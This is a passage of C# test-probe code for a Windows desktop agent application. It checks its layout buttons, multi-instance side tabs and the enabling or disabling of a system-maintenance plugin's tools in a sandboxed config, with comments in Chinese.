                            iconD = "icons=[" + string.Join(" | ", iconReads) + "] stripPx=" + stripPx
                                + " layout=[" + layout + "]";

                            selD = main.GuiTestLayoutSelectedRead();
                            selOk = selD == ExpectSel(4);   // 初始三栏全开=末键（左中右）选中

                            if (pngDir != null)
                            {
                                try
                                {
                                    Directory.CreateDirectory(pngDir);
                                    SavePng(RenderElement(main.GuiTestTitleRow()), Path.Combine(pngDir, "layout-title-all.png"));
                                }
                                catch { }
                            }
                        });
                        if (!btnOk) fail.Add("btn");
                        if (!iconOk) fail.Add("icon");
                        if (!selOk) fail.Add("sel");

                        // ③ 五键逐个真点：每步三栏意图/实际列宽/页签显隐/标题行界内/几何断言照旧，
                        // 外加选中位迁移（仅目标键选中）与本键图标形状恒定（建键一次成型，不随切换
                        // 变）。每轮先等 320ms——启动首次 SizeChanged 触发的输入宽冻结（防闪）恢复
                        // 计时器是 220ms Background 优先级，需 dispatcher 空闲才触发（几何断言里的
                        // 输入宽=ZCode 换算值依赖绑定恢复；不等则 frozen=1、input 停在冻结值）。
                        var perOpt = new List<string>();
                        for (int i = 0; i < expect.Length; i++)
                        {
                            int idx = i;
                            bool ok = false;
                            string d = "";
                            await Task.Delay(320);
                            await main.Dispatcher.InvokeAsync(() =>
                            {
                                bool clicked = main.GuiTestClickLayoutMode(idx);
                                var layout = main.GuiTestLayoutRead();
                                var icon = main.GuiTestLayoutIconRead(idx);
                                string sel = main.GuiTestLayoutSelectedRead();
                                bool selMoved = sel == ExpectSel(idx);   // 选中位迁移：仅目标键选中
                                bool tabOk = layout.Contains(" T=" + (expect[idx].C ? "1" : "0"));   // 中栏页签随中栏显隐
                                // 侧栏槽位（2026-11-05 用户裁定：中栏左缘展开把手删除）——
                                // 展开=5px 分隔位；收起=0，左缘不得再留 12px 把手槽。
                                bool slotOk = layout.Split(' ').Contains("S=" + (expect[idx].L ? "5" : "0"));
                                main.UpdateLayout();   // 同步出一轮布局再量界
                                main.UpdateLayout();   // 第二轮：宽度绑定（输入宽←会话列宽）走完
                                string b = null;
                                bool boundsOk = ParseTitleBounds(main.GuiTestTitleBounds(), out b);
                                string geomD = null;
                                bool geomOk = ParseChatGeometry(main.GuiTestChatColumnGeometry(),
                                    expect[idx].C, expect[idx].R, out geomD);
                                // 左缘内容可达（2026-10-29 用户实录：仅右栏 SQL 左栏悬停唤不出）：
                                // 文档卡贴窗口左缘时，12px 自绘 resize 热区不得盖住内容——
                                // 否则插件面板左缘（树行/行号槽）收不到鼠标。命中须归属文档卡。
                                string leftHit = main.GuiTestEdgeHit(4, main.ActualHeight / 2);
                                bool edgeOk = idx != 3 || leftHit == "doc";
                                // 聊天滚动条贴中栏右缘（2026-11-05 用户裁定「不要紧贴内容右侧」）：
                                // 中栏显示时条形右缘=聊天宿主右缘、宽 12、正文列居中；
                                // 中栏贴窗右缘（右栏收起）时该 12px 带须让给滚动条，不得被 resize 热区吞掉。
                                string sb = expect[idx].C ? main.GuiTestChatScrollBarGeometry() : "-";
                                string sbD = null;
                                bool sbOk = !expect[idx].C || ParseChatScrollBar(sb, out sbD);
                                bool chatFlushRight = expect[idx].C && !expect[idx].R;
                                string rightHit = chatFlushRight ? main.GuiTestEdgeHit(main.ActualWidth - 4, main.ActualHeight / 2) : "-";
                                bool rightEdgeOk = !chatFlushRight || rightHit != "band";
                                ok = clicked && icon == expectIcon[idx] && selMoved && tabOk && slotOk && boundsOk && geomOk && edgeOk
                                    && sbOk && rightEdgeOk
                                    && MatchPane(layout, "L", expect[idx].L, 264)
                                    && MatchPane(layout, "C", expect[idx].C, 0)
                                    && MatchPane(layout, "R", expect[idx].R, 320);
                                d = "c" + (clicked ? "1" : "0") + "s" + (selMoved ? "1" : "0") + "t" + (tabOk ? "1" : "0")
                                    + (slotOk ? "" : " SLOT-BAD")
                                    + " [" + layout + "] [" + icon + "] sel[" + sel + "] " + (boundsOk ? "b-ok" : "B-OUT[" + b + "]")
                                    + " e[" + (idx == 3 ? leftHit : "-") + "] r[" + rightHit + "] g[" + geomD + "]"
                                    + (expect[idx].C ? " sb[" + (sbD ?? sb) + "]" : "");
                                if (idx == 2 && pngDir != null)
                                {
                                    // 仅中栏目检产物（2026-10-29 回归）：整窗自绘（WinForms 输入卡呈空洞，
                                    // 恰好露出宿主几何——位置/宽度即居中判据）
                                    try { SavePng(RenderElement(main), Path.Combine(pngDir, "layout-chat-only-rtb.png")); }
                                    catch { }
                                }
                                if (idx == 3 && pngDir != null)
                                {
                                    try
                                    {
                                        SavePng(RenderElement(main.GuiTestTitleRow()), Path.Combine(pngDir, "layout-title-onlyright.png"));
                                    }
                                    catch { }
                                }
                            });
                            perOpt.Add((ok ? "ok" : "BAD") + idx + ":" + d);
                        }
                        optsOk = perOpt.All(p => p.StartsWith("ok"));
                        optsD = string.Join(" ", perOpt);
                        if (!optsOk) fail.Add("opts");

                        // ④ 窄窗切换（用户实录场景复现：不同栏位组合切换，窗口按钮组恒在窗内——
                        // 五键平铺后按钮组更宽，界内断言更吃紧）
                        await main.Dispatcher.InvokeAsync(() => main.Width = 960);
                        await Task.Delay(200);   // 窗口缩放链（冻结/比例化/列2 钳制）跑完
                        var narrowDetail = new List<string>();
                        int[] seq = { 2, 4, 3, 4 };   // 仅中栏→全部→仅右栏→全部（槽宽剧变组合）
                        foreach (int k in seq)
                        {
                            int idx6 = k;
                            bool ok6 = false;
                            string d6 = "";
                            await main.Dispatcher.InvokeAsync(() =>
                            {
                                main.GuiTestApplyLayoutMode(expect[idx6].L, expect[idx6].C, expect[idx6].R);
                                main.UpdateLayout();
                                string b6 = null;
                                ok6 = ParseTitleBounds(main.GuiTestTitleBounds(), out b6);
                                d6 = ok6 ? "b-ok" : "B-OUT[" + b6 + "]";
                            });
                            await Task.Delay(80);   // 放一帧给异步钳制（SizeChanged/冻结恢复）
                            await main.Dispatcher.InvokeAsync(() =>
                            {
                                main.UpdateLayout();
                                string b6b = null;
                                if (!ParseTitleBounds(main.GuiTestTitleBounds(), out b6b)) { ok6 = false; d6 = "B-OUT2[" + b6b + "]"; }
                            });
                            narrowDetail.Add((ok6 ? "ok" : "BAD") + idx6 + ":" + d6);
                        }
                        narrowOk = narrowDetail.All(p => p.StartsWith("ok"));
                        narrowD = string.Join(" ", narrowDetail);
                        if (!narrowOk) fail.Add("narrow");

                        // ⑤ 仅右栏贴边（2026-11-04 用户实录"编辑器和结果区的右侧还有那么宽的东西"）：
                        // 「仅右栏 → 改窗口宽」——SizeChanged 的铺满宽曾再减已归零的拖动列宽（-6px），
                        // 叠上卡片右侧 3px 呼吸位+1px 框线，合成 12px 窗口底色带。要求主区列和=网格宽、
                        // 卡片右缘=窗口右缘、右外边距/右框线=0，且右缘命中归属文档卡（resize 热区让位，
                        // 否则贴边后滚动条药丸整枚落在热区里拖不动）。
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestApplyLayoutMode(false, false, true));
                        await Task.Delay(120);
                        await main.Dispatcher.InvokeAsync(() => main.Width = 1100);   // 只右栏下改窗宽=行内根因触发条件
                        await Task.Delay(250);
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            main.UpdateLayout();
                            main.UpdateLayout();
                            var geo = main.GuiTestDocCardRightGeometry();
                            bool geoOk = ParseDocCardRight(geo, out flushD);
                            string edgeHit = main.GuiTestEdgeHit(main.ActualWidth - 4, main.ActualHeight / 2);
                            flushD += " hit=" + edgeHit;
                            flushOk = geoOk && edgeHit == "doc";
                        });
                        if (!flushOk) fail.Add("flush");
                        // 收尾真实点末键回三栏全开（restore 断言含选中位——仅左中右键选中）
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickLayoutMode(4));
                        await Task.Delay(120);
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            var layout = main.GuiTestLayoutRead();
                            string sel = main.GuiTestLayoutSelectedRead();
                            restoreOk = layout.Contains("L=1:") && layout.Contains("C=1:star") && layout.Contains("R=1:")
                                && sel == ExpectSel(4);
                            restoreD = "[" + layout + "] sel[" + sel + "]";
                        });
                        if (!restoreOk) fail.Add("restore");
                    }
                    catch (Exception ex) { fail.Add("ex:" + ex.GetType().Name + ":" + ex.Message); }
                    return (btnOk && iconOk && selOk && optsOk && narrowOk && restoreOk && flushOk ? "RESULT=PASS" : "RESULT=FAIL")
                        + " btn=[" + btnD + "] icon=[" + iconD + "] sel=[" + selD + "] opts=[" + optsD + "]"
                        + " narrow=[" + narrowD + "] restore=[" + restoreD + "]"
                        + " flush=[" + flushD + "]"
                        + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "");
                });
                File.WriteAllText(outFile, report ?? "null", new System.Text.UTF8Encoding(true));
                AppLogger.Info("[layoutprobe] " + report);
                exit = report != null && report.Contains("RESULT=PASS") ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            // 探针窗离屏（同 --plugpaneprobe 2026-10-28 修法：真实鼠标点进/悬上窗口会污染断言——
            // 布局键 hover 铺底/页签 hover 均受真实指针影响，须隔离真实输入）。
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[layoutprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--sidetabprobe：右栏页签容器端到端探针（2026-11-06 用户需求四连）——
        /// ① 空态启动器/＋菜单不再出现「独立终端窗口」；② 点 ＋ 只弹选择菜单（不直接开页签）；
        /// ③ 同类型插件可多开：注册一个带 InstanceFactory 的探针页签项，从菜单两次打开得两张
        /// 独立页签（标题 探针/探针 2、内容实例互不相同、关一张另一张存活）；④ 页签头最小宽 ≥96。
        /// 走真实注册表→＋菜单→MenuItem.Click→OpenRegisteredPane 链；SQL 插件链由
        /// --plugpaneprobe 覆盖。</summary>
        private static void RunSideTabProbe(string outFile, string pngDir)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var sb = new System.Text.StringBuilder();
                var fail = new List<string>();
                Action<bool, string, string> check = (cond, name, detail) =>
                {
                    sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                    if (!cond) fail.Add(name);
                };
                try
                {
                    await Task.Delay(600);   // 首刷/插件异步登记落定
                    // 探针页签项：多实例工厂（每次打开一个独立内容 + 独立关闭回调）
                    int seq = 0;
                    var closed = new List<int>();
                    var probeEntry = new WinAgent.UI.SidePaneEntry
                    {
                        Id = "probe:multi",
                        Title = "探针",
                        Order = 900,
                        // 单实例回落内容（工厂被临时关掉时探针仍能走到断言而不是空引用——红测用）
                        ContentFactory = () => new System.Windows.Controls.Border
                        {
                            Child = new System.Windows.Controls.TextBlock { Text = "probe single" },
                            Tag = "probe-single",
                        },
                    };
                    probeEntry.InstanceFactory = () =>
                    {
                        int n = ++seq;
                        var content = new System.Windows.Controls.Border
                        {
                            Background = System.Windows.Media.Brushes.Transparent,
                            Child = new System.Windows.Controls.TextBlock { Text = "probe instance " + n },
                            Tag = "probe-" + n,
                        };
                        return new WinAgent.UI.SidePaneEntry
                        {
                            Id = "probe:multi",
                            Title = "探针",
                            ContentFactory = () => content,
                            OnClosed = () => closed.Add(n),
                        };
                    };
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        WinAgent.UI.SidePaneRegistry.Register(probeEntry);
                        main.GuiTestApplyLayoutMode(false, true, true);
                        main.UpdateLayout();
                    });
                    await Task.Delay(300);

                    // ① 空态启动器：硬编码「独立终端窗口」入口已删，注册表插件入口动态出现
                    string launcher = "";
                    await main.Dispatcher.InvokeAsync(() => launcher = main.GuiTestSideLauncherTitles() ?? "");
                    check(launcher.IndexOf("独立终端窗口", StringComparison.Ordinal) < 0,
                        "空态启动器无「独立终端窗口」", "titles=[" + launcher + "]");
                    check(launcher.IndexOf("探针", StringComparison.Ordinal) >= 0,
                        "空态启动器含注册表插件入口", "titles=[" + launcher + "]");

                    // ② 点 ＋：只弹选择菜单，不直接开页签
                    bool menuOpened = false;
                    await main.Dispatcher.InvokeAsync(() => menuOpened = main.GuiTestClickAddTabButton());
                    await Task.Delay(200);
                    string menu = "";
                    int countAfterClick = -1;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        menu = main.GuiTestSideTabMenuTitles() ?? "";
                        countAfterClick = main.GuiTestSideTabCount;
                    });
                    check(menuOpened, "点＋弹出选择菜单", "opened=" + menuOpened);
                    check(menu.IndexOf("探针", StringComparison.Ordinal) >= 0, "菜单含探针入口", "menu=[" + menu + "]");
                    check(menu.IndexOf("独立终端窗口", StringComparison.Ordinal) < 0, "菜单无「独立终端窗口」", "menu=[" + menu + "]");
                    check(countAfterClick == 0, "点＋只弹菜单不开页签", "tabs=" + countAfterClick);
                    if (pngDir != null)
                    {
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            main.GuiTestSaveTitleRowPng(Path.Combine(pngDir, "sidetabs-menu.png"));
                        }
                        catch { }
                    }

                    // ③ 同一多实例插件从菜单打开两次 = 两张独立页签
                    bool click1 = false;
                    await main.Dispatcher.InvokeAsync(() => click1 = main.GuiTestClickSideTabMenuItem("探针"));
                    await Task.Delay(250);
                    bool menuOpened2 = false;
                    await main.Dispatcher.InvokeAsync(() => menuOpened2 = main.GuiTestClickAddTabButton());
                    await Task.Delay(150);
                    bool click2 = false;
                    await main.Dispatcher.InvokeAsync(() => click2 = main.GuiTestClickSideTabMenuItem("探针"));
                    await Task.Delay(350);
                    int tabCount = -1;
                    string titles = "", widths = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        tabCount = main.GuiTestSideTabCount;
                        titles = main.GuiTestSideTabTitles() ?? "";
                        widths = main.GuiTestSideTabHeaderWidths() ?? "";
                    });
                    check(menuOpened2, "第二次点＋菜单仍可打开", "opened=" + menuOpened2);
                    check(click1 && click2, "菜单两次点击均生效", "click1=" + click1 + " click2=" + click2);
                    check(tabCount == 2, "同类型插件开出两张页签", "count=" + tabCount + " titles=[" + titles + "]");
                    check(titles == "探针|探针 2", "第二张页签带序号", "titles=[" + titles + "]");

                    // ④ 页签头宽度（MinWidth 96 生效）；两张内容实例互不相同
                    int w1 = -1;
                    var wparts = widths.Split('|');
                    if (wparts.Length > 0) int.TryParse(wparts[0], out w1);
                    check(w1 >= 96, "页签头最小宽 ≥96", "widths=[" + widths + "]");

                    // ④b ✕ 靠右（2026-11-06 用户裁定「页签头的关闭按钮要靠右」）：✕ 右缘贴页签
                    // 右内边距（8px），与标题之间留出弹性空隙——短标题也不再紧跟文字居中偏左。
                    string closeGeom = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        closeGeom = main.GuiTestSideTabCloseGeometry() ?? "";
                    });
                    var closeParts = closeGeom.Split('|');
                    bool closeRight = closeParts.Length == 2;
                    foreach (var cp in closeParts)
                    {
                        var f = cp.Split(',');
                        int inset, gap;
                        if (f.Length != 3 || !int.TryParse(f[1], out inset) || !int.TryParse(f[2], out gap)
                            || inset < 6 || inset > 9 || gap < 24)
                            closeRight = false;
                    }
                    check(closeRight, "✕ 靠右（右缘内缩 8px、与标题留弹性空隙）", "geom=[w,inset,gap]=" + closeGeom);
                    object c1 = null, c2 = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        c1 = main.GuiTestSideTabContentByTitle("探针");
                        c2 = main.GuiTestSideTabContentByTitle("探针 2");
                    });
                    check(c1 != null && c2 != null && !ReferenceEquals(c1, c2),
                        "两张页签内容实例互不相同", "same=" + ReferenceEquals(c1, c2));
                    if (pngDir != null)
                    {
                        try
                        {
                            main.GuiTestSaveTitleRowPng(Path.Combine(pngDir, "sidetabs-row.png"));
                        }
                        catch { }
                    }

                    // ⑤ 关一张：另一张存活；关闭善后只作用于被关实例
                    bool closedOne = false;
                    await main.Dispatcher.InvokeAsync(() => closedOne = main.GuiTestCloseSideTabByTitle("探针"));
                    await Task.Delay(300);
                    int countAfterClose = -1;
                    string titlesAfterClose = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        countAfterClose = main.GuiTestSideTabCount;
                        titlesAfterClose = main.GuiTestSideTabTitles() ?? "";
                    });
                    check(closedOne && countAfterClose == 1 && titlesAfterClose == "探针 2",
                        "关一张另一张存活", "count=" + countAfterClose + " titles=[" + titlesAfterClose + "]");
                    check(closed.Contains(1) && !closed.Contains(2),
                        "关闭善后只作用于被关实例", "closed=[" + string.Join(",", closed) + "]");

                    // ⑥ 关闭后重开：最小空号复用（探针 2 在，新开叫回「探针」）
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestClickAddTabButton());
                    await Task.Delay(150);
                    bool click3 = false;
                    await main.Dispatcher.InvokeAsync(() => click3 = main.GuiTestClickSideTabMenuItem("探针"));
                    await Task.Delay(300);
                    string titlesReopen = "";
                    int countReopen = -1;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        titlesReopen = main.GuiTestSideTabTitles() ?? "";
                        countReopen = main.GuiTestSideTabCount;
                    });
                    check(click3 && countReopen == 2
                        && titlesReopen.IndexOf("探针 2", StringComparison.Ordinal) >= 0
                        && titlesReopen.Split('|').Count(x => x == "探针") == 1,
                        "关闭后重开复用最小空号", "titles=[" + titlesReopen + "]");
                    if (pngDir != null)
                    {
                        try { main.GuiTestSaveTitleRowPng(Path.Combine(pngDir, "sidetabs-reopen.png")); }
                        catch { }
                    }

                    // 收尾：扫掉探针页签，避免残留影响后续同进程断言
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.GuiTestCloseSideTabMenu();
                        main.GuiTestCloseSideTabByTitle("探针");
                        main.GuiTestCloseSideTabByTitle("探针 2");
                    });
                    await Task.Delay(150);
                }
                catch (Exception ex)
                {
                    sb.AppendLine("[FAIL] exception " + ex);
                    fail.Add("exception");
                }
                string report = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
                    + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                    + Environment.NewLine + sb;
                File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                AppLogger.Info("[sidetabprobe] " + report.Replace(Environment.NewLine, " | "));
                exit = fail.Count == 0 ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[sidetabprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--pluginlistprobe：右栏「插件」页签端到端探针（2026-11-06 系统维护插件化）。
        /// 配置隔离（审计修正）：进程内把 Program.Config 换成临时目录副本——开关落盘（ConfigStore.
        /// MutateQuiet→Save）只写探针沙箱，**不读不写用户 %AppData%\WinAgent\config.json**
        ///（正在运行的宿主持有旧快照，被探针写坏会互相覆盖）。断言链：
        /// ＋菜单/空态启动器含「插件」→ 开页签见 内置组「系统维护」＋已装插件两段 →
        /// 拨开关停用 → config 落 disabled＋HarnessToolSet.Build() 无 os_*（read/run_command 仍在、
        /// run_command 描述剥 os_* 句）＋提示词无 os_* 策略行＋win-health-check 技能隐＋
        /// 派发门兜底 [ERROR] → 拨回启用 → 全部恢复。</summary>
        private static void RunPluginListProbe(string outFile, string pngDir)
        {
            // 沙箱前置：数据目录（日志/会话库）也进临时目录，再 InitCommon，最后换临时 config
            var sandbox = Path.Combine(Path.GetTempPath(), "winagent-pluginlistprobe");
            try { Directory.CreateDirectory(sandbox); } catch { }
            Environment.SetEnvironmentVariable("WINAGENT_DATA_DIR", sandbox);
            InitCommon();
            var sandboxConfigPath = Path.Combine(sandbox, "config.json");
            Config = HarnessConfig.Load(sandboxConfigPath);   // internal 注缝（--selftest 同款）；Save 只写沙箱

            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var sb = new System.Text.StringBuilder();
                var fail = new List<string>();
                Action<bool, string, string> check = (cond, name, detail) =>
                {
                    sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                    if (!cond) fail.Add(name);
                };
                Func<string> promptText = () =>
                {
                    try { return CodingSystemPrompt.Build(sandbox, null, null); }
                    catch (Exception ex) { return "prompt-exception: " + ex.Message; }
                };
                try
                {
                    await Task.Delay(600);   // 首刷落定
                    string osName = WinAgent.Services.Lang.T("builtinPlugins.osMaintenance.name");
                    string osDescFragment = "os_";

                    // ① ＋菜单/空态启动器出现「插件」入口（注册表驱动）
                    string launcher = "";
                    await main.Dispatcher.InvokeAsync(() => launcher = main.GuiTestSideLauncherTitles() ?? "");
                    check(launcher.IndexOf("插件", StringComparison.Ordinal) >= 0,
                        "空态启动器含「插件」入口", "titles=[" + launcher + "]");
                    bool menuOpened = false;
                    await main.Dispatcher.InvokeAsync(() => menuOpened = main.GuiTestClickAddTabButton());
                    await Task.Delay(200);
                    string menu = "";
                    await main.Dispatcher.InvokeAsync(() => menu = main.GuiTestSideTabMenuTitles() ?? "");
                    check(menuOpened && menu.IndexOf("插件", StringComparison.Ordinal) >= 0,
                        "＋菜单含「插件」入口", "menu=[" + menu + "]");

                    // ② 打开「插件」页签：内置组「系统维护」行＋已装插件段都在
                    bool clickPane = false;
                    await main.Dispatcher.InvokeAsync(() => clickPane = main.GuiTestClickSideTabMenuItem("插件"));
                    await Task.Delay(300);
                    string paneTexts = "";
                    int tabCount = -1;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        tabCount = main.GuiTestSideTabCount;
                        var content = main.GuiTestSideTabContentByTitle("插件");
                        paneTexts = content == null ? "" : string.Join("|", CollectTexts(content));
                    });
                    check(clickPane && tabCount == 1, "「插件」页签打开", "tabs=" + tabCount);
                    check(paneTexts.IndexOf(osName, StringComparison.Ordinal) >= 0,
                        "页签含内置组「" + osName + "」行", "has=" + (paneTexts.IndexOf(osName, StringComparison.Ordinal) >= 0));
                    check(paneTexts.IndexOf(WinAgent.Services.Lang.T("sidepane.plugins.builtinSection"), StringComparison.Ordinal) >= 0
                          && paneTexts.IndexOf(WinAgent.Services.Lang.T("sidepane.plugins.installedSection"), StringComparison.Ordinal) >= 0,
                        "页签含两段（内置组/已安装）", "sections=" + (paneTexts.IndexOf("Section", StringComparison.Ordinal) >= 0));

                    // ②b 空态启动器不得透出（2026-11-06 用户实测截图报告）：启动器（▸ 终端/插件/SQL）
                    // 是底层常驻设计，靠页签内容不透明背景遮盖——插件页签为 WPF 控件，须自带不透明底。
                    bool paneOpaque = false;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        var content = main.GuiTestSideTabContentByTitle("插件");
                        paneOpaque = content is System.Windows.Controls.ScrollViewer sv
                            && sv.Background is System.Windows.Media.SolidColorBrush b
                            && b.Color.A == 255;
                    });
                    check(paneOpaque, "插件页签内容背景不透明（空态启动器不透出）", "opaque=" + paneOpaque);

                    // ③ 默认态（无记录=启用）：工具/提示词/技能全在
                    bool hasOsToolDefault = HarnessToolSet.Build().Any(t => string.Equals(t.Function?.Name, "os_sysinfo", StringComparison.Ordinal));
                    string promptDefault = promptText();
                    // 技能发现用沙箱目录作工作目录：exe 目录本身含 .agents\skills，会被项目链以
                    // distance=0 拾得（非 install 源）——门控过滤只作用于 install 源（用户自装不藏）。
                    var skillsDefault = Core.Services.SkillResolver.Discover(sandbox);
                    check(hasOsToolDefault, "默认态工具表含 os_sysinfo", "has=" + hasOsToolDefault);
                    check(promptDefault.IndexOf("os_* tools", StringComparison.Ordinal) >= 0,
                        "默认态提示词含 os_* 策略行", "has=" + (promptDefault.IndexOf("os_* tools", StringComparison.Ordinal) >= 0));
                    check(skillsDefault.Any(sk => sk.Name == "win-health-check"),
                        "默认态技能含 win-health-check", "has=" + skillsDefault.Any(sk => sk.Name == "win-health-check"));

                    // ④ 拨开关停用：UI 开关（重建后的树里重新找）→ config/工具表/描述/提示词/技能/派发门
                    bool toggledOff = false;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        var sw = FindSwitchByRowText(main, osName);
                        if (sw != null) { sw.IsChecked = false; toggledOff = true; }
                    });
                    await Task.Delay(250);
                    string stateOff = null;
                    main.Dispatcher.Invoke(new Action(() =>
                    {
                        Core.Plugins.PluginStateRecord rec;
                        Config.Agent.Plugins.TryGetValue("os-maintenance", out rec);
                        stateOff = rec?.State;
                    }));
                    var toolsOff = HarnessToolSet.Build();
                    var osToolsOff = toolsOff.Where(t => (t.Function?.Name ?? "").StartsWith("os_", StringComparison.Ordinal)).ToList();
                    var runCmd = toolsOff.FirstOrDefault(t => string.Equals(t.Function?.Name, "run_command", StringComparison.Ordinal));
                    string promptOff = promptText();
                    var skillsOff = Core.Services.SkillResolver.Discover(sandbox);
                    string gateResult = null;
                    bool blocked = ToolDispatcher.IsToolBlockedByPlugin("os_sysinfo");
                    try { gateResult = ToolDispatcher.InvokeOnSta("os_sysinfo", new object[0]); } catch (Exception ex) { gateResult = "invoke-exception: " + ex.Message; }
                    check(toggledOff, "拨开关停用（UI 找到开关并拨到关）", "toggled=" + toggledOff);
                    check(stateOff == Core.Plugins.PluginStates.Disabled,
                        "停用落盘（沙箱 config）", "state=" + stateOff);
                    check(osToolsOff.Count == 0, "停用后工具表无 os_*", "count=" + osToolsOff.Count);
                    check(toolsOff.Any(t => string.Equals(t.Function?.Name, "read", StringComparison.Ordinal))
                          && runCmd != null,
                        "停用后 read/run_command 仍在", "has=" + (runCmd != null));
                    check(runCmd != null && runCmd.Function.Description != null
                          && runCmd.Function.Description.IndexOf(osDescFragment + " tools", StringComparison.Ordinal) < 0,
                        "run_command 描述已剥 os_* 建议句", "contains=" + (runCmd?.Function?.Description.IndexOf(osDescFragment + " tools", StringComparison.Ordinal) >= 0));
                    check(promptOff.IndexOf("os_* tools", StringComparison.Ordinal) < 0
                          && promptOff.IndexOf("SYSTEM-DOMAIN WRITES", StringComparison.Ordinal) < 0,
                        "停用后提示词无 os_* 两句", "osLine=" + (promptOff.IndexOf("os_* tools", StringComparison.Ordinal) >= 0));
                    check(!skillsOff.Any(sk => sk.Name == "win-health-check"),
                        "停用后 win-health-check 技能隐", "has=" + skillsOff.Any(sk => sk.Name == "win-health-check"));
                    check(blocked && gateResult != null && gateResult.StartsWith("[ERROR]", StringComparison.Ordinal),
                        "派发门兜底返回 [ERROR]", "blocked=" + blocked + " head=" + (gateResult == null ? "(null)" : gateResult.Substring(0, Math.Min(30, gateResult.Length))));

                    // ⑤ 拨回启用：全部恢复（重建后的树里重新找开关）
                    bool toggledOn = false;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        var sw = FindSwitchByRowText(main, osName);
                        if (sw != null) { sw.IsChecked = true; toggledOn = true; }
                    });
                    await Task.Delay(250);
                    var toolsOn = HarnessToolSet.Build();
                    string stateOn = null;
                    main.Dispatcher.Invoke(new Action(() =>
                    {
                        Core.Plugins.PluginStateRecord rec;
                        Config.Agent.Plugins.TryGetValue("os-maintenance", out rec);
                        stateOn = rec?.State;
                    }));
                    var skillsOn = Core.Services.SkillResolver.Discover(sandbox);
                    check(toggledOn && stateOn == Core.Plugins.PluginStates.Enabled
                          && toolsOn.Any(t => string.Equals(t.Function?.Name, "os_sysinfo", StringComparison.Ordinal)),
                        "拨回启用后工具表恢复", "state=" + stateOn);
                    check(skillsOn.Any(sk => sk.Name == "win-health-check"),
                        "拨回启用后技能恢复", "has=" + skillsOn.Any(sk => sk.Name == "win-health-check"));

                    // PNG 目检：页签内容（停用态是过渡态，这里采最终启用态整窗）
                    if (pngDir != null)
                    {
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            await main.Dispatcher.InvokeAsync(() =>
                            {
                                main.UpdateLayout();
                                var content = main.GuiTestSideTabContentByTitle("插件") as System.Windows.Media.Visual;
                                if (content != null)
                                {
                                    var bounds = System.Windows.Media.VisualTreeHelper.GetDescendantBounds(content);
                                    var rtb = new System.Windows.Media.Imaging.RenderTargetBitmap(
                                        (int)Math.Ceiling(bounds.Width <= 0 ? 900 : bounds.Width),
                                        (int)Math.Ceiling(bounds.Height <= 0 ? 700 : bounds.Height), 96, 96,
                                        System.Windows.Media.PixelFormats.Pbgra32);
                                    rtb.Render(content);
                                    var enc = new System.Windows.Media.Imaging.PngBitmapEncoder();
                                    enc.Frames.Add(System.Windows.Media.Imaging.BitmapFrame.Create(rtb));
                                    using (var fs = File.Create(Path.Combine(pngDir, "pluginlist-pane.png")))
                                        enc.Save(fs);
                                }
                            });
                        }
                        catch { }
                    }

                    // 收尾：关页签
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabByTitle("插件"));
                    await Task.Delay(150);
                }
                catch (Exception ex)
                {
                    sb.AppendLine("[FAIL] exception " + ex);
                    fail.Add("exception");
                }
                string report = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
